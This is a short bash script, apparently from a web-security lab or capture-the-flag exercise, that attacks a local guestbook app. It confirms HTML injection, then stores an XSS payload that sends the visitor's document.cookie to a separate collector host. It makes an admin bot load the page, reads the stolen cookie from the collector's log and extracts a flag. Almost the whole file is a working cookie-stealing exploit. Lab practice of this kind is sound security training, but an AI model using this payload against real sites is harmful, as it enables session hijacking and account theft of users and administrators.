#!/usr/bin/env bash
# 11 Stored XSS from a Kali terminal: store a test tag, store the cookie stealer, make the admin view the page.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
curl -s -X POST $A/reset >/dev/null; curl -s -X POST $T/guestbook/clear >/dev/null
curl -s -X POST $T/guestbook --data-urlencode 'msg=<b>zq1</b>' >/dev/null
curl -s $T/guestbook | grep -o '<b>zq1</b>' | head -1
curl -s -X POST $T/guestbook --data-urlencode "msg=<script>new Image().src='$A/collect?c='+encodeURIComponent(document.cookie)</script>" >/dev/null
curl -s -G $T/bot/visit --data-urlencode demo=11 --data-urlencode "url=$T/guestbook" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w11
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w11 | head -1)"
